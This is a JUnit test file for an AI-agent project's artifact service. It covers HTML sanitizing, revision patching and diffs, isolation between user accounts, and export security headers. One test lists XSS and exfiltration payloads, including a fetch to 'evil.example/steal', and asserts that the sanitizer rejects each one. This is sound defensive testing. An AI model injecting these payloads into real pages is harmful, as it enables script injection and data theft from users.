package com.yangbin.yangbinaiagent;

import com.fasterxml.jackson.databind.ObjectMapper;
import com.yangbin.yangbinaiagent.artifacts.ArtifactSanitizer;
import com.yangbin.yangbinaiagent.artifacts.ArtifactSanitizer.Kind;
import com.yangbin.yangbinaiagent.artifacts.ArtifactService;
import com.yangbin.yangbinaiagent.controller.ArtifactController;
import com.yangbin.yangbinaiagent.runtime.AgentEventBus;
import com.yangbin.yangbinaiagent.security.UserContext;
import com.yangbin.yangbinaiagent.storage.AccountStorageRegistry;
import org.junit.jupiter.api.Test;
import org.junit.jupiter.api.io.TempDir;
import org.springframework.http.MediaType;
import org.springframework.test.web.servlet.MockMvc;
import org.springframework.test.web.servlet.setup.MockMvcBuilders;

import java.nio.file.Files;
import java.nio.file.Path;
import java.util.List;
import java.util.Map;

import static org.junit.jupiter.api.Assertions.*;
import static org.springframework.test.web.servlet.request.MockMvcRequestBuilders.get;
import static org.springframework.test.web.servlet.request.MockMvcRequestBuilders.post;
import static org.springframework.test.web.servlet.result.MockMvcResultMatchers.header;
import static org.springframework.test.web.servlet.result.MockMvcResultMatchers.status;

class ArtifactCanvasServiceTest {
    private static final ObjectMapper JSON = new ObjectMapper();
    private static final UserContext.User ALICE = new UserContext.User("a".repeat(32), "user");
    private static final UserContext.User BOB = new UserContext.User("b".repeat(32), "user");

    @TempDir
    Path temp;

    private ArtifactService newService() {
        var registry = new AccountStorageRegistry(temp, 1 << 20, true);
        return new ArtifactService(registry, new AgentEventBus());
    }

    @Test
    void sanitizerBlocksExternalScriptsFetchParentEscapeAndInlineHandlers() {
        List<String> unsafePayloads = List.of(
                "<script src=\"https://evil.example/a.js\"></script>",
                "<script>fetch('https://evil.example/steal')</script>",
                "<script>window.parent.postMessage('x','*')</script>",
                "<img src=\"x\" onerror=\"alert(1)\"/>",
                "<a href=\"javascript:alert(1)\">click</a>",
                "<iframe src=\"https://evil.example\"></iframe>"
        );
        for (String payload : unsafePayloads) {
            assertThrows(IllegalArgumentException.class,
                    () -> ArtifactSanitizer.validateContent(Kind.HTML, payload),
                    "Expected sanitizer rejection for: " + payload);
        }
        String safe = "<section><h2>Cascade</h2><p>Pass +18.3pp</p></section>";
        assertEquals(safe, ArtifactSanitizer.validateContent(Kind.HTML, safe));
    }

    @Test
    void walPersistenceSurgicalPatchDiffAndCrossAccountIsolation() throws Exception {
        ArtifactService first = newService();
        var created = UserContext.call(ALICE, () -> first.create(
                "conv-1",
                Kind.HTML,
                "指标卡片",
                "<div class=\"card\">\n  <h3>Latency</h3>\n  <p>422 ms</p>\n</div>",
                "v1 初始"
        ));
        assertEquals(1, created.currentRevision());

        // Ambiguous or missing target fails closed.
        assertThrows(IllegalArgumentException.class, () -> UserContext.call(ALICE,
                () -> first.patchRevision(created.artifactId(), "<div>", "<section>", "bad")));
        assertThrows(IllegalArgumentException.class, () -> UserContext.call(ALICE,
                () -> first.patchRevision(created.artifactId(), "not-present", "x", "bad")));

        var patched = UserContext.call(ALICE, () -> first.patchRevision(
                created.artifactId(),
                "<p>422 ms</p>",
                "<p>21 ms (-95%)</p>",
                "优化后延迟"
        ));
        assertEquals(2, patched.currentRevision());

        var diff = UserContext.call(ALICE, () -> first.diff(created.artifactId(), 1, 2));
        assertEquals(1, diff.added());
        assertEquals(1, diff.removed());

        // Bob cannot read or patch Alice's artifact.
        assertThrows(java.util.NoSuchElementException.class,
                () -> UserContext.call(BOB, () -> first.get(created.artifactId())));
        assertTrue(UserContext.call(BOB, () -> first.list(null)).isEmpty());

        // Re-open fresh WAL instance to verify durable persistence.
        ArtifactService reloaded = newService();
        var restored = UserContext.call(ALICE, () -> reloaded.get(created.artifactId()));
        assertEquals(2, restored.currentRevision());
        assertTrue(restored.latest().content().contains("21 ms (-95%)"));

        // MockMvc HTTP contract & export CSP header + fixture export for Real Chrome test.
        MockMvc mvc = MockMvcBuilders.standaloneSetup(new ArtifactController(reloaded)).build();
        mvc.perform(get("/ai/artifacts")).andExpect(status().isUnauthorized());

        String createRes = UserContext.call(ALICE, () -> {
            try {
                return mvc.perform(post("/ai/artifacts")
                                .contentType(MediaType.APPLICATION_JSON)
                                .content(JSON.writeValueAsString(Map.of(
                                        "conversationId", "conv-demo",
                                        "kind", "SVG",
                                        "title", "Cascade SVG",
                                        "content", "<svg xmlns=\"http://www.w3.org/2000/svg\" width=\"240\" height=\"80\"><rect width=\"240\" height=\"80\" rx=\"12\" fill=\"#0f172a\"/><text x=\"20\" y=\"48\" fill=\"#38bdf8\" font-size=\"20\">v1.1.0 Live SVG</text></svg>"
                                ))))
                        .andExpect(status().isOk())
                        .andReturn().getResponse().getContentAsString();
            } catch (Exception e) { throw new RuntimeException(e); }
        });
        var second = JSON.readTree(createRes);
        String exported = UserContext.call(ALICE, () -> {
            try {
                return mvc.perform(get("/ai/artifacts/" + created.artifactId() + "/export"))
                        .andExpect(status().isOk())
                        .andExpect(header().string("X-Content-Type-Options", "nosniff"))
                        .andReturn().getResponse().getContentAsString();
            } catch (Exception e) { throw new RuntimeException(e); }
        });
        assertTrue(exported.contains("Content-Security-Policy"));
        assertTrue(exported.contains("21 ms (-95%)"));

        Path fixture = Path.of("target/v110-f01-fixture.json");
        Files.createDirectories(fixture.getParent());
        Files.writeString(fixture, JSON.writeValueAsString(Map.of(
                "initial", List.of(patched, JSON.readValue(second.toString(), Object.class)),
                "diff12", diff
        )));
    }
}
